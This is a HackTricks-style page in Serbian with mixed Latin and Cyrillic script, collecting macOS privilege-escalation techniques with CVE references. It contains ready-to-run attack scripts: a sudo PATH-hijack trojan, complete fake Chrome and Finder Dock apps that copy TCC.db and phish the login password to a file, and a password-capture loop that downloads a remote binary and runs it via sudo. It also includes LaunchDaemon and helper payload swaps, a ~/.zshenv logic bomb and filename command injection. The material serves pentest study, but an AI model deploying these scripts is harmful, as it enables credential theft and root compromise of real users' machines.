# <span class="translation-source-anchor" id="macos-privilege-escalation"></span>Eskalacija privilegija u macOS-u

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tcc-privilege-escalation"></span>TCC eskalacija privilegija

Ako ste došli ovde tražeći TCC eskalaciju privilegija, idite na:


{{#ref}}
macos-security-protections/macos-tcc/
{{#endref}}

## <span class="translation-source-anchor" id="linux-privesc"></span>Eskalacija privilegija u Linuxu

Mnoge tehnike eskalacije privilegija koje utiču na Linux ili druge sisteme slične Unixu primenjuju se i na macOS. Pogledajte:


{{#ref}}
../../linux-hardening/linux-basics/linux-privilege-escalation/README.md
{{#endref}}

## <span class="translation-source-anchor" id="user-interaction"></span>Interakcija s korisnikom

### <span class="translation-source-anchor" id="sudo-hijacking"></span>Preotimanje sudo-a

Originalnu [tehniku otmice sudo komande možete pronaći u objavi o eskalaciji privilegija u Linuxu](../../linux-hardening/linux-basics/linux-privilege-escalation/index.html#sudo-hijacking).

Međutim, macOS **zadržava** korisnikov **`PATH`** kada pokrene **`sudo`**. To znači da bi se ovaj napad mogao izvesti i tako što bi se **oteli drugi izvršni fajlovi** koje žrtva i dalje pokreće pri **korišćenju komande sudo:**

```bash
# Let's hijack ls in /opt/homebrew/bin, as this is usually already in the users PATH
cat > /opt/homebrew/bin/ls <<'EOF'
#!/bin/bash
if [ "$(id -u)" -eq 0 ]; then
    whoami > /tmp/privesc
fi
/bin/ls "$@"
EOF
chmod +x /opt/homebrew/bin/ls

# victim
sudo ls
```

Imajte na umu da će korisnik koji koristi terminal vrlo verovatno imati **instaliran Homebrew**. Zato je moguće oteti izvršne fajlove u direktorijumu **`/opt/homebrew/bin`**.

### <span class="translation-source-anchor" id="dock-impersonation"></span>Lažno predstavljanje Dock-a

Uz malo **socijalnog inženjeringa** , možete se **predstaviti kao, na primer, Google Chrome** u Dock-u, a zapravo izvršiti sopstvenu skriptu:

{{#tabs}}
{{#tab name="Chrome Impersonation"}}
Neki predlozi:

- Proverite da li se u Dock-u nalazi Chrome; ako ga ima, **uklonite** taj unos i **dodajte** **lažni** **unos za Chrome na isto mesto** u nizu Dock-a.

<details>
<summary>Skripta za lažno predstavljanje Chrome-a u Dock-u</summary>

```bash
#!/bin/sh

# THIS REQUIRES GOOGLE CHROME TO BE INSTALLED (TO COPY THE ICON)
# If you want to removed granted TCC permissions: > delete from access where client LIKE '%Chrome%';

rm -rf /tmp/Google\ Chrome.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Google\ Chrome.app/Contents/MacOS
mkdir -p /tmp/Google\ Chrome.app/Contents/Resources

# Payload to execute
cat > /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main() {
    char *cmd = "open /Applications/Google\\\\ Chrome.app & "
                "sleep 2; "
                "osascript -e 'tell application \"Finder\"' -e 'set homeFolder to path to home folder as string' -e 'set sourceFile to POSIX file \"/Library/Application Support/com.apple.TCC/TCC.db\" as alias' -e 'set targetFolder to POSIX file \"/tmp\" as alias' -e 'duplicate file sourceFile to targetFolder with replacing' -e 'end tell'; "
                "PASSWORD=$(osascript -e 'Tell application \"Finder\"' -e 'Activate' -e 'set userPassword to text returned of (display dialog \"Enter your password to update Google Chrome:\" default answer \"\" with hidden answer buttons {\"OK\"} default button 1 with icon file \"Applications:Google Chrome.app:Contents:Resources:app.icns\")' -e 'end tell' -e 'return userPassword'); "
                "echo $PASSWORD > /tmp/passwd.txt";
    system(cmd);
    return 0;
}
EOF

gcc /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c -o /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome
rm -rf /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c

chmod +x /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome

# Info.plist
cat << 'EOF' > /tmp/Google\ Chrome.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Google Chrome</string>
    <key>CFBundleIdentifier</key>
    <string>com.google.Chrome</string>
    <key>CFBundleName</key>
    <string>Google Chrome</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Google Chrome
cp /Applications/Google\ Chrome.app/Contents/Resources/app.icns /tmp/Google\ Chrome.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Google Chrome.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
sleep 0.1
killall Dock
```

</details>

{{#endtab}}

{{#tab name="Finder Impersonation"}}
Neki predlozi:

- **Ne možete ukloniti Finder iz Dock-a**, pa ako nameravate da ga dodate u Dock, možete postaviti lažni Finder odmah pored pravog. Da biste to uradili, morate **dodati unos za lažni Finder na početak niza Dock-a**.
- Druga mogućnost je da ga ne postavite u Dock, već samo da ga otvorite; „Finder traži dozvolu za upravljanje Finder-om“ nije toliko čudno.
- Druga mogućnost za **eskalaciju privilegija do root-a bez traženja** lozinke, uz odvratan dijalog, jeste da Finder zaista zatraži lozinku kako bi izvršio privilegovanu radnju:
  - Zatražite od Finder-a da kopira novu datoteku **`/etc/pam.d`** u **`sudo`** („Finder želi da kopira sudo“ će pisati u dijalogu koji traži lozinku)
  - Zatražite od Finder-a da kopira novi **dodatak za autorizaciju** (Možete odabrati ime datoteke tako da u dijalogu za unos lozinke piše „Finder želi da kopira Finder.bundle“)

<details>
<summary>Skripta za lažno predstavljanje Finder-a u Dock-u</summary>

```bash
#!/bin/sh

# THIS REQUIRES Finder TO BE INSTALLED (TO COPY THE ICON)
# If you want to removed granted TCC permissions: > delete from access where client LIKE '%finder%';

rm -rf /tmp/Finder.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Finder.app/Contents/MacOS
mkdir -p /tmp/Finder.app/Contents/Resources

# Payload to execute
cat > /tmp/Finder.app/Contents/MacOS/Finder.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main() {
    char *cmd = "open /System/Library/CoreServices/Finder.app & "
                "sleep 2; "
                "osascript -e 'tell application \"Finder\"' -e 'set homeFolder to path to home folder as string' -e 'set sourceFile to POSIX file \"/Library/Application Support/com.apple.TCC/TCC.db\" as alias' -e 'set targetFolder to POSIX file \"/tmp\" as alias' -e 'duplicate file sourceFile to targetFolder with replacing' -e 'end tell'; "
                "PASSWORD=$(osascript -e 'Tell application \"Finder\"' -e 'Activate' -e 'set userPassword to text returned of (display dialog \"Finder needs to update some components. Enter your password:\" default answer \"\" with hidden answer buttons {\"OK\"} default button 1 with icon file \"System:Library:CoreServices:Finder.app:Contents:Resources:Finder.icns\")' -e 'end tell' -e 'return userPassword'); "
                "echo $PASSWORD > /tmp/passwd.txt";
    system(cmd);
    return 0;
}
EOF

gcc /tmp/Finder.app/Contents/MacOS/Finder.c -o /tmp/Finder.app/Contents/MacOS/Finder
rm -rf /tmp/Finder.app/Contents/MacOS/Finder.c

chmod +x /tmp/Finder.app/Contents/MacOS/Finder

# Info.plist
cat << 'EOF' > /tmp/Finder.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Finder</string>
    <key>CFBundleIdentifier</key>
    <string>com.apple.finder</string>
    <key>CFBundleName</key>
    <string>Finder</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Finder
cp /System/Library/CoreServices/Finder.app/Contents/Resources/Finder.icns /tmp/Finder.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Finder.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
sleep 0.1
killall Dock
```

</details>

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="password-prompt-phishing--sudo-reuse"></span>Fišing dijalogom za lozinku + ponovna upotreba sudo-a

Zlonamerni softver često zloupotrebljava interakciju korisnika da bi **uhvatio lozinku koja omogućava upotrebu sudo-a** i programski je ponovo koristio. Uobičajen tok:

1. Identifikujte prijavljenog korisnika pomoću `whoami`.
2. **Ponavljajte zahteve za lozinku** dok `dscl . -authonly "$user" "$pw"` ne vrati uspeh.
3. Keširajte akreditive (npr. `/tmp/.pass`) i pokrećite privilegovane radnje pomoću `sudo -S` (lozinka preko standardnog ulaza).

Primer minimalnog niza:

```bash
user=$(whoami)
while true; do
  read -s -p "Password: " pw; echo
  dscl . -authonly "$user" "$pw" && break
done
printf '%s\n' "$pw" > /tmp/.pass
curl -o /tmp/update https://example.com/update
printf '%s\n' "$pw" | sudo -S xattr -c /tmp/update && chmod +x /tmp/update && /tmp/update
```

Ukradena lozinka zatim može ponovo da se upotrebi za **uklanjanje Gatekeeper karantina pomoću `xattr -c`**, kopiranje LaunchDaemon-a ili drugih privilegovanih datoteka i neinteraktivno pokretanje dodatnih faza.<sup>[[1]](#references)</sup>

#### <span class="translation-source-anchor" id="validating-captured-passwords-through-pam"></span>Provera uhvaćenih lozinki preko PAM-a

Upit za lozinku sa bezbednim poljem za unos, koji izgleda kao izvorni, može da prikupi lozinku korisničkog naloga i proveri je u istom procesu putem PAM-a, umesto pokretanja `dscl`, `security` ili `osascript`. Pozivalac pokreće PAM transakciju pomoću `pam_start`, prosleđuje unetu lozinku putem povratnog poziva za razgovor, poziva `pam_authenticate` i zatvara transakciju pomoću `pam_end`. Neuspešna provera može da vrati korisnika u polje za lozinku; uspešna provera potvrđuje lozinku bez pokretanja zasebnog procesa za verifikaciju. Sama PAM autentifikacija **ne** daje pozivaocu veća ovlašćenja niti odobrava privilegovane operacije.<sup>[[9]](#references)[[10]](#references)</sup>

Ako se lozinke za prijavu i Keychain podudaraju, uhvaćena lozinka može da se upotrebi i za radnje koje zahtevaju aktuelnu lozinku za Keychain; pogledajte [ograničenja ACL-a i liste particija za Keychain](../macos-red-teaming/macos-keychain.md).<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="newer-macos-specific-vectors-20232026"></span>Noviji vektori specifični za macOS (2023–2026)

### <span class="translation-source-anchor" id="deprecated-authorizationexecutewithprivileges-still-usable"></span>Zastareli `AuthorizationExecuteWithPrivileges` i dalje može da se koristi

`AuthorizationExecuteWithPrivileges` je zastareo od verzije 10.7, ali **i dalje radi u Sonoma/Sequoia**. Mnogi komercijalni programi za ažuriranje pozivaju `/usr/libexec/security_authtrampoline` sa putanjom kojoj se ne veruje. Ako ciljni binarni fajl može da menja korisnik, možete podmetnuti trojanca i iskoristiti legitimni upit za lozinku:

```bash
# find vulnerable helper calls
log stream --info --predicate 'eventMessage CONTAINS "security_authtrampoline"'

# replace expected helper
cp /tmp/payload /Users/me/Library/Application\ Support/Target/helper
chmod +x /Users/me/Library/Application\ Support/Target/helper
# when the app updates, the root prompt spawns your payload
```

Kombinujte ovo sa **prethodno opisanim trikovima za lažno predstavljanje** da biste prikazali uverljiv dijalog za lozinku.


### <span class="translation-source-anchor" id="privileged-helper--xpc-triage"></span>Analiza privilegovanih pomoćnih programa / XPC-a

Mnoge moderne ranjivosti za podizanje privilegija u macOS-u, koje pogađaju programe trećih strana, prate isti obrazac: **LaunchDaemon sa ovlašćenjima root-a** izlaže **Mach/XPC servis** iz direktorijuma **`/Library/PrivilegedHelperTools`**, a zatim pomoćni program ili **ne proverava klijenta**, proverava ga **prekasno** (trka u PID-u) ili izlaže **metod sa ovlašćenjima root-a** koji koristi **putanju/skriptu pod kontrolom korisnika**. Ova klasa grešaka stoji iza mnogih nedavnih propusta u pomoćnim programima VPN klijenata, pokretača igara i programa za ažuriranje.<sup>[[2]](#references)</sup>

Kontrolna lista za brzu trijažu:

```bash
ls -l /Library/PrivilegedHelperTools /Library/LaunchDaemons
plutil -p /Library/LaunchDaemons/*.plist 2>/dev/null | rg 'MachServices|Program|ProgramArguments|Label'
for f in /Library/PrivilegedHelperTools/*; do
  echo "== $f =="
  codesign -dvv --entitlements :- "$f" 2>&1 | rg 'identifier|TeamIdentifier|com.apple'
  strings "$f" | rg 'NSXPC|xpc_connection|AuthorizationCopyRights|authTrampoline|/Applications/.+\.sh'
done
```

Posebno obratite pažnju na pomoćne programe koji:

- nastavljaju da prihvataju zahteve **nakon deinstalacije** zato što je posao ostao učitan u `launchd`
- izvršavaju skripte ili čitaju konfiguraciju iz **`/Applications/...`** ili drugih putanja u koje mogu da upisuju korisnici koji nisu root
- ослањају се на **проверу засновану на PID-у** или **проверу само према ID-у пакета** , које се могу злоупотребити услед трке

За више детаља о грешкама у ауторизацији помоћних програма погледајте [ову страницу](macos-proces-abuse/macos-ipc-inter-process-communication/macos-xpc/macos-xpc-authorization.md).

### <span class="translation-source-anchor" id="filesystem-paths-passed-to-a-root-shell"></span>Путање до датотека прослеђене коренској љусци

Привилеговани агент за надгледање датотека може да претвори обично креирање датотеке у извршавање кода ако форматира путању `srcFile` или `trgfile` из догађаја у команду и покрене је помоћу `NSTask` као `/bin/bash -c`. У пријављеним верзијама Proofpoint ITM macOS агента 4.4.3.148–5.0.1, основни FAM сервис је то радио када је OneDrive Known Folder Move (KFM) пријавио промене у управљаном директоријуму `~/Documents` или `~/Desktop`. Двоструки наводници око путање је **нису** заштитили: Bash и даље извршава `$(...)` и обрнуте наводнике унутар двоструких наводника.<sup>[[11]](#references)</sup>

За овлашћено тестирање потврдите да се FAM покреће као root и прима догађаје из директоријума којим управља OneDrive KFM. Контролисано име датотеке мора дословно да садржи синтаксу љуске, без њеног извршавања у љусци из које се датотека креира. Име датотеке не може да садржи `/`, па се замена која садржи путању не може користити као једно име датотеке. Проверите ефективни идентитет сервиса уместо да га закључујете на основу власништва над маркерском датотеком.<sup>[[11]](#references)</sup>

**Неисправна проба са именом датотеке:** Пример испод не креира жељену датотеку. `/` у дословној замени третира се као сепаратор путање, а не као део имена датотеке, па коначним читањем није могуће потврдити извршавање са root привилегијама.<sup>[[11]](#references)</sup>

```bash
touch "$HOME/Documents/"'$(id > /tmp/fam-root-proof)'
cat /tmp/fam-root-proof
```

Иста грешка са прослеђивањем путање љусци јавила се и током провера ознака Microsoft Information Protection (MIP) на датотекама `.docx`, `.xlsx` и `.pptx`: `OITMIPLabels.initWithFile:` је састављао команду љуске за `/usr/bin/file`, док је `getXMLFromDoc:` састављао команду за `unzip -p` и `docProps/custom.xml`. Ово је **алтернативни начин покретања исте инјекције**, а не засебан механизам експлоатације; пре тестирања потврдите да функција за обраду ознака заиста обрађује контролисану датотеку.<sup>[[11]](#references)</sup>

При бинарној анализи прегледајте места позива `NSTask setLaunchPath:` у Mach-O агенту за ARM64, пратите употребу стринга `/bin/bash` и испратите аргументе `NSString stringWithFormat:` до путања догађаја система датотека или докумената. Користите `fs_usage` да бисте повезали креирање датотеке, испоруку преко FileProvider-а и обраду у сервису. Пријављене методе користиле су исти образац покретања љуске; погледајте [преглед macOS апликација](macos-apps-inspecting-debugging-and-fuzzing/index.html#fs_usage) за основе праћења.<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="packagekit-script-environment-inheritance-cve-2024-27822"></span>Наслеђивање окружења скрипти PackageKit-а (CVE-2024-27822)

Док Apple то није исправио у **Sonoma 14.5**, **Ventura 13.6.7** и **Monterey 12.7.5**, инсталације које покрене корисник преко **`Installer.app`** / **`PackageKit.framework`** могле су да извршавају **PKG скрипте као root, у окружењу тренутног корисника**. То значи да би пакет који користи **`#!/bin/zsh`** учитао нападачеву датотеку **`~/.zshenv`** и покренуо је са привилегијама **root** када би жртва инсталирала пакет.<sup>[[3]](#references)</sup>

Ово је посебно занимљиво као **логичка бомба**: потребни су вам само почетни приступ корисничком налогу и датотека за покретање љуске у коју можете да уписујете, након чега чекате да корисник покрене било који рањиви инсталатер заснован на **zsh** . Ово се углавном **не** односи на примене преко **MDM/Munki** , јер се оне извршавају у окружењу root корисника.<sup>[[3]](#references)</sup>

```bash
# inspect a vendor pkg for shell-based install scripts
pkgutil --expand-full Target.pkg /tmp/target-pkg
find /tmp/target-pkg -type f \( -name preinstall -o -name postinstall \) -exec head -n1 {} \;
rg -n '^#!/bin/(zsh|bash)' /tmp/target-pkg

# logic bomb example for vulnerable zsh-based installers
echo 'id > /tmp/pkg-root' >> ~/.zshenv
```

Ако желите детаљнији преглед злоупотребе специфичне за инсталатере, погледајте и [ову страницу](macos-files-folders-and-binaries/macos-installers-abuse.md).

### <span class="translation-source-anchor" id="installer-destination-collision-via-localized"></span>Sukob odredišta instalacije putem `.localized`

Neki instalacioni programi trećih strana registruju osnovni LaunchDaemon čija je izvršna datoteka navedena fiksnom putanjom unutar `/Applications/Target.app`. Ako napadač može prvi da kreira taj paket aplikacije sa **drugačijim identifikatorom paketa**, Installer može da sačuva mamac i smesti pravu aplikaciju u `/Applications/Target.localized/Target.app`. Daemon i dalje pokazuje na prvobitnu putanju. Zato izvršna datoteka koju kontroliše napadač unutar paketa-mamca kasnije može da se pokrene kao root.<sup>[[8]](#references)</sup>

Važni preduslovi su:<sup>[[8]](#references)</sup>

1. Napadač može da kreira očekivanu putanju aplikacije ili da je kontroliše.
2. Paket ne uklanja aplikaciju koja je u sukobu.
3. Privilegovani zadatak koristi hardkodiranu putanju unutar te aplikacije.
4. Korisnik ili MDM procedura instalira paket i registruje zadatak.

Potražite premeštene pakete aplikacija, a zatim pregledajte odredišta LaunchDaemon-a pomoću petlje za nabrajanje u sledećem odeljku:<sup>[[8]](#references)</sup>

```bash
find /Applications -type d -name '*.localized' -prune -print
for app in /Applications/*.app; do
  [ -d "$app" ] && stat -f '%Su:%Sg %Sp %N' "$app"
done
```

Bezbedniji instalacioni program utvrđuje konačnu lokaciju paketa aplikacije i čuva privilegovane izvršne datoteke na lokaciji u vlasništvu root-a, kao što je `/Library/PrivilegedHelperTools`. Takođe treba da proveri vlasništvo i potpis koda pre registracije ili pokretanja zadatka.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="writable-launchdaemon-target-hijack"></span>Otmica upisivog odredišta LaunchDaemon-a

Plist za LaunchDaemon može biti u vlasništvu root-a, dok njegovo polje `Program` ili prvi unos u `ProgramArguments` upućuje na direktorijum u koji korisnik može da upisuje. Proverite **celu putanju**, a ne samo dozvole izvršne datoteke. Ako se u nadređeni direktorijum može upisivati, napadač može da preimenuje izvršnu datoteku u vlasništvu root-a i na istoj putanji napravi njenu zamenu. Zamena se pokreće kao root pri sledećem pokretanju zadatka. Dovoljno je ponovno pokretanje računara ili uobičajeno ponovno pokretanje usluge. Napadaču nisu potrebne dozvole za pokretanje komande `launchctl bootstrap` u sistemskom domenu.<sup>[[7]](#references)</sup>

Najpre nabrojte svako odredište i njegov neposredno nadređeni direktorijum:<sup>[[7]](#references)</sup>

```bash
for p in /Library/LaunchDaemons/*.plist; do
  target=$(plutil -extract Program raw -o - "$p" 2>/dev/null)
  [ -n "$target" ] ||
    target=$(plutil -extract ProgramArguments.0 raw -o - "$p" 2>/dev/null)
  [ -n "$target" ] || continue
  printf '\n%s -> %s\n' "$p" "$target"
  ls -ld "$target" "$(dirname "$target")" 2>/dev/null
done
```

Kada je datoteka ili njen nadređeni direktorijum upisiv, sačuvajte originalnu binarnu datoteku i zamenite putanju izvršnim korisnim sadržajem. Zatim sačekajte da se već učitani daemon ponovo pokrene.<sup>[[7]](#references)</sup>

```bash
target=/path/from/the/plist
mv "$target" "$target.real"
cp /tmp/payload "$target"
chmod 755 "$target"
```

### <span class="translation-source-anchor" id="xnu-smr-credential-pointer-race-cve-2025-24118"></span>Uslov trke oko pokazivača na akreditive XNU SMR (CVE-2025-24118)

Ranjiva putanja `kauth_cred_proc_update` ažurirala je `proc_ro.p_ucred` pomoću neatomskog API-ja `zalloc_ro_mut` dok su SMR čitači učitavali pokazivač bez zaključavanja. Javno dostupan okidač koristi posebno pripremljenu setgid binarnu datoteku. Jedna nit naizmenično menja stvarni i efektivni ID grupe, dok druga nit više puta poziva sistemski poziv kao što je `getgid()`.<sup>[[4]](#references)</sup>

```c
// Writer thread inside a setgid binary
while (1) {
    setgid(real_gid);
    setgid(effective_gid);
}
// Reader thread
while (1) observed_gid = getgid();
```

Tretirajte ovo kao **primitiv za izazivanje uslova trke**, a ne kao gotov exploit za dobijanje root pristupa. Objavljeni PoC demonstrira neispravan, delimično upisan pokazivač na akreditive. Obično se završava panikom kernela. Istraživač je reprodukovao oštećenje samo na Intelu i nije obezbedio determinističku kontrolu nad rezultujućim objektom akreditiva. Apple je promenio ažuriranje tako da koristi atomsku zamenu pokazivača u macOS-u 15.3.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="sip-bypass-via-migration-assistant-migraine-cve-2023-32369"></span>Zaobilaženje SIP-a putem Migration Assistant-a („Migraine“, CVE-2023-32369)

Čak i kada već imate root pristup, SIP i dalje blokira upisivanje na sistemske lokacije. Greška **Migraine** zloupotrebljava ovlašćenje Migration Assistant-a `com.apple.rootless.install.heritable` da pokrene podređeni proces koji nasleđuje zaobilaženje SIP-a i prepisuje zaštićene putanje (npr. `/System/Library/LaunchDaemons`).<sup>[[5]](#references)</sup> Lanac:

1. Dobiti root pristup na aktivnom sistemu.
2. Aktivirati `systemmigrationd` pomoću posebno oblikovanog stanja tako da pokrene binarnu datoteku pod kontrolom napadača.
3. Iskoristiti nasleđeno ovlašćenje za izmenu datoteka zaštićenih SIP-om, uz trajno zadržavanje izmene i nakon ponovnog pokretanja.

### <span class="translation-source-anchor" id="nspredicatexpc-expression-smuggling-cve-2023-2353023531-bug-class"></span>Prokrijumčarenje izraza NSPredicate/XPC (klasa grešaka CVE-2023-23530/23531)

Više Apple demona prihvata objekte **NSPredicate** putem XPC-a i proverava samo polje `expressionType`, koje je pod kontrolom napadača. Oblikovanjem predikata koji izračunava proizvoljne selektore možete postići **izvršavanje koda u root/system XPC servisima** (npr. `coreduetd`, `contextstored`). U kombinaciji s početnim izlaskom iz aplikacionog sandboxa, to omogućava **eskalaciju privilegija bez upita korisniku**. Potražite XPC krajnje tačke koje deserijalizuju predikate i nemaju robusnu visitor implementaciju.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="tcc---root-privilege-escalation"></span>TCC – eskalacija root privilegija

### <span class="translation-source-anchor" id="cve-2020-9771---mount_apfs-tcc-bypass-and-privilege-escalation"></span>CVE-2020-9771 - zaobilaženje TCC-a i eskalacija privilegija pomoću mount_apfs

**Bilo koji korisnik** (čak i korisnik bez privilegija) može da kreira i montira Time Machine snimak pomoću opcije `-o noowners` i da **pristupi SVIM datotekama** u tom snimku, zaobilazeći provere vlasništva na aktivnom volumenu. Jedina potrebna privilegija jeste da aplikacija koja se koristi (kao što je `Terminal`) ima **pun pristup disku** (`kTCCServiceSystemPolicyAllfiles`).

Komande i potpuno objašnjenje nalaze se na stranici o zaobilaženjima TCC-a:

{{#ref}}
macos-security-protections/macos-tcc/macos-tcc-bypasses/README.md
{{#endref}}

## <span class="translation-source-anchor" id="sensitive-information"></span>Osetljive informacije

Ovo može biti korisno za eskalaciju privilegija:


{{#ref}}
macos-files-folders-and-binaries/macos-sensitive-locations.md
{{#endref}}

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Pentest Partners – 2025, godina infostealera](https://www.pentestpartners.com/security-blog/2025-the-year-of-the-infostealer/)
- [2] [CVE-2024-30165: lokalna eskalacija privilegija u AWS Client VPN-u za macOS](https://blog.emkay64.com/macos/CVE-2024-30165-finding-and-exploiting-aws-client-vpn-on-macos-for-local-privilege-escalation/)
- [3] [CVE-2024-27822: eskalacija privilegija u macOS PackageKit-u](https://khronokernel.com/macos/2024/06/03/CVE-2024-27822.html)
- [4] [TRAVERTINE: CVE-2025-24118](https://jprx.io/cve-2025-24118/)
- [5] [Microsoft „Migraine“ SIP заобилажење (CVE-2023-32369)](https://www.microsoft.com/en-us/security/blog/2023/05/30/new-macos-vulnerability-migraine-could-bypass-system-integrity-protection/)
- [6] [Trellix Advanced Research Center – Нова класа грешака за ескалацију привилегија на macOS-у и iOS-у (CVE-2023-23530/23531)](https://www.trellix.com/en-sg/blogs/research/trellix-advanced-research-center-discovers-a-new-privilege-escalation-bug-class-on-macos-and-ios/)
- [7] [Отмица LaunchDaemon-а: ескалација привилегија и постојаност преко несигурних дозвола фасцикле](https://bradleyjkemp.dev/post/launchdaemon-hijacking/)
- [8] [LPE на macOS-у преко директоријума .localized](https://theevilbit.github.io/posts/localized/)
- [9] [Jamf Threat Labs – PamStealer: злонамерни софтвер за macOS који се представља као апликација за управљање клипбордом](https://www.jamf.com/blog/pamstealer-macos-infostealer-applescript-rust/)
- [10] [Kaspersky Securelist – MacSync под лупом](https://securelist.com/macsync-new-version/121383/)
- [11] [Bishop Fox – убризгавање root команди у Proofpoint ITM за macOS путем FAM-а](https://bishopfox.com/blog/proofpoint-itm-4-4-3-148-5-0-1)
